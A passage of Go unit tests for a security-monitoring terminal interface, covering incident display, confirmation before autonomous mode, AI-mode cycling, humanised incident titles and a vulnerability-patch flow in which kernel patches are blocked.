		UndoExpiresAt: &undoExp,
		CreatedAt:     now,
	})
	fb.mu.Unlock()
	m = drainCmd(m, m.fetchAuditCmd(), 10)
	withUndoView := stripANSI(m.View())
	if !strings.Contains(withUndoView, "↺ Reversible audit action: firewall_action on 139.162.187.79") {
		t.Fatalf("expected real firewall_action undo banner to show, got:\n%s", withUndoView)
	}
}

type v052AutoFakeBackend struct {
	*fakeBackend
	autoCalls   []bool
	aiModeCalls []string
}

func (a *v052AutoFakeBackend) SetAutonomousMode(_ context.Context, enabled bool) (bool, error) {
	a.mu.Lock()
	defer a.mu.Unlock()
	if a.actionErr != nil {
		return false, a.actionErr
	}
	a.autoCalls = append(a.autoCalls, enabled)
	a.meta.AutonomousMode = enabled
	return enabled, nil
}

func (a *v052AutoFakeBackend) SetAIMode(_ context.Context, mode string) (string, error) {
	a.mu.Lock()
	defer a.mu.Unlock()
	if a.actionErr != nil {
		return "", a.actionErr
	}
	a.aiModeCalls = append(a.aiModeCalls, mode)
	a.meta.AIMode = mode
	return mode, nil
}

func TestV052_TUI_ManualNotResolvableAndAutonomousToggle(t *testing.T) {
	now := time.Date(2026, 12, 27, 1, 0, 0, 0, time.UTC)

	t.Run("ActionManual incident is never marked READY [Enter/a]", func(t *testing.T) {
		m, fb, _ := bootstrapTestModel(t, 144, 44)
		fb.mu.Lock()
		fb.incidents = []core.Incident{
			{
				ID:                "inc-manual-mayday",
				NodeID:            "hub-de-1",
				Source:            "intrusion",
				Title:             "MAYDAY: /etc/vigil accessed (/etc/vigil/config.yaml) by PID 187337 (python3)",
				Severity:          core.SeverityCritical,
				Verdict:           core.VerdictCompromise,
				Summary:           "Authorized operator session",
				ProposedPlan:      "No host action.",
				CanResolve:        false,
				RecommendedAction: core.ActionManual,
				Status:            core.IncidentStatusOpen,
				CreatedAt:         now,
				UpdatedAt:         now,
			},
		}
		fb.mu.Unlock()

		m, cmd := pressKey(m, "2")
		m = drainCmd(m, cmd, 10)

		viewPlain := stripANSI(m.View())
		if strings.Contains(viewPlain, "READY [Enter/a]") {
			t.Fatalf("ActionManual incident must NOT show READY [Enter/a] badge, got:\n%s", viewPlain)
		}

		// Pressing Enter or 'a' must NOT open confirm modal and must explain manual review.
		m, cmd = pressKey(m, "enter")
		m = drainCmd(m, cmd, 5)
		if m.overlay != overlayNone {
			t.Fatalf("expected no confirm overlay on ActionManual incident, got %v", m.overlay)
		}
		if !strings.Contains(m.toastText, "Manual review required") {
			t.Fatalf("expected manual review toast, got %q", m.toastText)
		}
	})

	t.Run("Global hotkey A toggles Autonomous Sentinel Mode and renders AUTO badge", func(t *testing.T) {
		fb := newFakeBackend("hub-de-1")
		ab := &v052AutoFakeBackend{fakeBackend: fb}
		m := NewModel(Options{Backend: ab})
		m.nowFn = func() time.Time { return now }
		next, initCmd := m.Update(tea.WindowSizeMsg{Width: 144, Height: 44})
		m = next.(Model)
		if c := m.Init(); c != nil {
			m = drainCmd(m, c, 12)
		}
		m = drainCmd(m, initCmd, 12)

		if strings.Contains(stripANSI(m.View()), "⚡ AUTO") {
			t.Fatalf("AUTO badge must not be shown while autonomous mode is OFF")
		}

		// Press 'A' -> opens confirmAutonomousMode modal.
		m, _ = pressKey(m, "A")
		if m.overlay != overlayConfirm || m.confirm.kind != confirmAutonomousMode || !m.confirm.boolVal {
			t.Fatalf("expected confirmAutonomousMode(true) modal on 'A', got overlay=%v confirm=%+v", m.overlay, m.confirm)
		}
		m, cmd := pressKey(m, "y")
		m = drainCmd(m, cmd, 12)

		ab.mu.Lock()
		calls := append([]bool(nil), ab.autoCalls...)
		ab.mu.Unlock()
		if len(calls) != 1 || !calls[0] {
			t.Fatalf("expected SetAutonomousMode(true) call, got %v", calls)
		}
		if !strings.Contains(stripANSI(m.View()), "AUTO") {
			t.Fatalf("expected AUTO badge in header after enabling Autonomous Mode, got:\n%s", stripANSI(m.View()))
		}

		// Help overlay documents [A] and [M].
		m, _ = pressKey(m, "?")
		helpPlain := stripANSI(m.View())
		if !strings.Contains(helpPlain, "Toggle Autonomous Sentinel Mode") {
			t.Fatalf("expected Help overlay to document A shortcut")
		}
		if !strings.Contains(helpPlain, "Cycle AI mode (eco/bal/deep)") {
			t.Fatalf("expected Help overlay to document M shortcut")
		}
		m, _ = pressKey(m, "esc")

		// Press 'M' -> cycles balanced -> deep -> eco -> balanced.
		m, cmd = pressKey(m, "M")
		m = drainCmd(m, cmd, 12)
		if !strings.Contains(stripANSI(m.View()), "DEEP") {
			t.Fatalf("expected DEEP header badge after cycling from balanced, got:\n%s", stripANSI(m.View()))
		}
		m, cmd = pressKey(m, "M")
		m = drainCmd(m, cmd, 12)
		if !strings.Contains(stripANSI(m.View()), "ECO") {
			t.Fatalf("expected ECO header badge after second M press, got:\n%s", stripANSI(m.View()))
		}
	})

	t.Run("Tab 2 Incidents fetches and retains resolving incidents alongside open", func(t *testing.T) {
		m, fb, _ := bootstrapTestModel(t, 144, 44)
		fb.mu.Lock()
		fb.incidents = []core.Incident{
			{
				ID:        "inc-open-1",
				NodeID:    "hub-de-1",
				Source:    "services",
				Title:     "Open service alert",
				Severity:  core.SeverityHigh,
				Status:    core.IncidentStatusOpen,
				CreatedAt: now,
				UpdatedAt: now,
			},
			{
				ID:        "inc-resolving-1",
				NodeID:    "hub-de-1",
				Source:    "services",
				Title:     "Currently resolving service alert",
				Severity:  core.SeverityCritical,
				Status:    core.IncidentStatusResolving,
				CreatedAt: now.Add(-time.Minute),
				UpdatedAt: now.Add(time.Minute),
			},
		}
		fb.mu.Unlock()

		m, cmd := pressKey(m, "2")
		m = drainCmd(m, cmd, 12)

		var seenResolving bool
		for _, inc := range m.filteredIncidents() {
			if inc.ID == "inc-resolving-1" {
				seenResolving = true
				break
			}
		}
		if !seenResolving {
			t.Fatalf("expected Tab 2 Actionable filter to fetch & display resolving incident, got %+v", m.filteredIncidents())
		}
		if !strings.Contains(stripANSI(m.View()), "Currently resolving") {
			t.Fatalf("expected resolving incident visible in Tab 2 view, got:\n%s", stripANSI(m.View()))
		}
	})
}

func TestV052HumanizeIncidentTitleAndThreatHuntReadiness(t *testing.T) {
	if got := humanizeIncidentTitle(core.Incident{
		Source:   "intrusion",
		Title:    "MAYDAY: /etc/vigil accessed (/etc/vigil/config.yaml) by PID 187337 (python3)",
		Evidence: `{"access":"read","pid":187337}`,
	}); got != "Vigil config accessed by python3" {
		t.Fatalf("got %q, want %q", got, "Vigil config accessed by python3")
	}

	if got := humanizeIncidentTitle(core.Incident{
		Source:   "intrusion",
		Title:    "MAYDAY: /var/lib/vigil/keys accessed (/var/lib/vigil/keys/node.key) by PID 44 (cat)",
		Evidence: `{"access":"write"}`,
	}); got != "Private key modified by cat" {
		t.Fatalf("got %q, want %q", got, "Private key modified by cat")
	}

	if got := humanizeIncidentTitle(core.Incident{
		Source:  "threat_hunt",
		NodeID:  "hub-de-1",
		Title:   "Threat Hunt: hub-de-1",
		Verdict: core.VerdictMisconfig,
		Summary: "Issues are hygiene: 5 unmanaged listeners",
	}); got != "Host hardening findings (hub-de-1)" {
		t.Fatalf("got %q, want %q", got, "Host hardening findings (hub-de-1)")
	}

	if got := humanizeIncidentTitle(core.Incident{
		Source:  "threat_hunt",
		NodeID:  "hub-de-1",
		Title:   "Threat Hunt: hub-de-1",
		Verdict: core.VerdictMisconfig,
		Summary: "Docker socket permissions too broad.",
	}); got != "Security hygiene report (hub-de-1)" {
		t.Fatalf("got %q, want %q", got, "Security hygiene report (hub-de-1)")
	}

	emptyHunt := core.Incident{
		Source:            "threat_hunt",
		Status:            core.IncidentStatusOpen,
		CanResolve:        true,
		RecommendedAction: core.ActionResolve,
		PlannedActions:    nil,
	}
	if incidentIsResolvable(emptyHunt) {
		t.Fatal("expected threat_hunt with empty PlannedActions NOT to be marked resolvable")
	}

	actionableHunt := emptyHunt
	actionableHunt.PlannedActions = []core.PlannedAction{{Tool: "systemd_action", Op: "restart", Target: "nginx"}}
	if !incidentIsResolvable(actionableHunt) {
		t.Fatal("expected threat_hunt with validated PlannedActions to be resolvable")
	}
}

type fakePatchBackend struct {
	*fakeBackend
	planFn      func(ctx context.Context, id string) (*core.VulnPatchPlan, error)
	applyCalls  []string
	applyResult *core.VulnPatchResult
}

func (f *fakePatchBackend) PlanVulnPatch(ctx context.Context, id string) (*core.VulnPatchPlan, error) {
	return f.planFn(ctx, id)
}

func (f *fakePatchBackend) ApplyVulnPatch(_ context.Context, id string) (*core.VulnPatchResult, error) {
	f.applyCalls = append(f.applyCalls, id)
	return f.applyResult, nil
}

func TestV052VulnsFixKeyPreFlightConfirmAndBlockedKernelModal(t *testing.T) {
	fb := newFakeBackend("de-hub")
	now := time.Now().UTC()
	fb.vulns = []core.VulnFinding{
		{
			ID: "v-brotli", NodeID: "msk-node-1", CVE: "CVE-2026-111497", KEV: true, CVSS: 9.8,
			Pkg: "brotli", Version: "1.0.9-2build6", PatchAvailable: true, PatchVersion: "1.0.9-2ubuntu0.1",
			Status: core.VulnStatusOpen, DetectedAt: now, UpdatedAt: now,
		},
		{
			ID: "v-kern", NodeID: "msk-node-1", CVE: "CVE-2026-53266", KEV: true, CVSS: 8.8,
			Pkg: "linux", Version: "5.15.0-164.174", PatchAvailable: true, PatchVersion: "5.15.0-198.208",
			Status: core.VulnStatusOpen, DetectedAt: now, UpdatedAt: now,
		},
	}

	patchFB := &fakePatchBackend{
		fakeBackend: fb,
		planFn: func(_ context.Context, id string) (*core.VulnPatchPlan, error) {
			if id == "v-kern" {
				return &core.VulnPatchPlan{
					VulnID: id, NodeID: "msk-node-1", CVE: "CVE-2026-53266", Package: "linux",
					CanPatch: false, SafeToApply: false, RequiresReboot: true,
					RiskLevel: "blocked", Verdict: "reboot_required", AnalyzedBy: "deterministic",
					Summary: "Kernel upgrade requires a host reboot.",
				}, nil
			}
			return &core.VulnPatchPlan{
				VulnID: id, NodeID: "msk-node-1", CVE: "CVE-2026-111497", Package: "brotli",
				CurrentVersion: "1.0.9-2build6", TargetVersion: "1.0.9-2ubuntu0.1",
				AffectedCVEs:     []string{"CVE-2026-111497"},
				ResolvedPackages: []string{"libbrotli1", "brotli"},
				CanPatch:         true, SafeToApply: true, RiskLevel: "low", Verdict: "safe_patch",
				AnalyzedBy: "llm", Summary: "Safe decoder bounds patch.",
			}, nil
		},
		applyResult: &core.VulnPatchResult{
			OK: true, VulnID: "v-brotli", NodeID: "msk-node-1", Package: "brotli",
			Upgraded: true, FixedCount: 1, PostCheckOK: true,
			PostCheckSummary: "All services healthy · rescan verified 1 fixed CVE(s)",
		},
	}

	m := NewModel(Options{Backend: patchFB, InitialTab: TabVulns})
	nextM, cmd := m.Update(tea.WindowSizeMsg{Width: 140, Height: 40})
	m = drainCmd(nextM.(Model), cmd, 10)
	m = drainCmd(m, m.Init(), 10)
	// Trigger initial fetch on Vulns tab.
	m, cmd = pressKey(m, "r")
	m = drainCmd(m, cmd, 10)

	// 1. Selected first item (v-brotli): press 'f' -> runs PlanVulnPatch & opens confirmPatchVuln modal!
	m, cmd = pressKey(m, "f")
	m = drainCmd(m, cmd, 10)
	if m.overlay != overlayConfirm || m.confirm.kind != confirmPatchVuln || m.confirm.blocked {
		t.Fatalf("expected non-blocked confirmPatchVuln modal, got overlay=%v confirm=%+v", m.overlay, m.confirm)
	}
	if !strings.Contains(m.confirm.summary, "[AI]") || !strings.Contains(m.confirm.plan, "libbrotli1") {
		t.Fatalf("expected AI summary and resolved pkgs in modal, confirm=%+v", m.confirm)
	}
	// Confirm with 'y' -> executes ApplyVulnPatch!
	m, cmd = pressKey(m, "y")
	m = drainCmd(m, cmd, 10)
	if len(patchFB.applyCalls) != 1 || patchFB.applyCalls[0] != "v-brotli" {
		t.Fatalf("expected ApplyVulnPatch(v-brotli), got %v", patchFB.applyCalls)
	}

	// 2. Move down to v-kern (kernel): press 'f' -> blocked modal where 'y' is ignored!
	m, _ = pressKey(m, "j")
	m, cmd = pressKey(m, "f")
	m = drainCmd(m, cmd, 10)
	if m.overlay != overlayConfirm || m.confirm.kind != confirmPatchVuln || !m.confirm.blocked {
		t.Fatalf("expected blocked confirmPatchVuln modal for kernel, got overlay=%v confirm=%+v", m.overlay, m.confirm)
	}
	m, cmd = pressKey(m, "y")
	m = drainCmd(m, cmd, 10)
	if len(patchFB.applyCalls) != 1 {
		t.Fatalf("blocked modal MUST ignore 'y' and not apply kernel patch, got %v", patchFB.applyCalls)
	}
	m, _ = pressKey(m, "esc")
	if m.overlay != overlayNone {
		t.Fatalf("expected Esc to close blocked modal, got %v", m.overlay)
	}
}
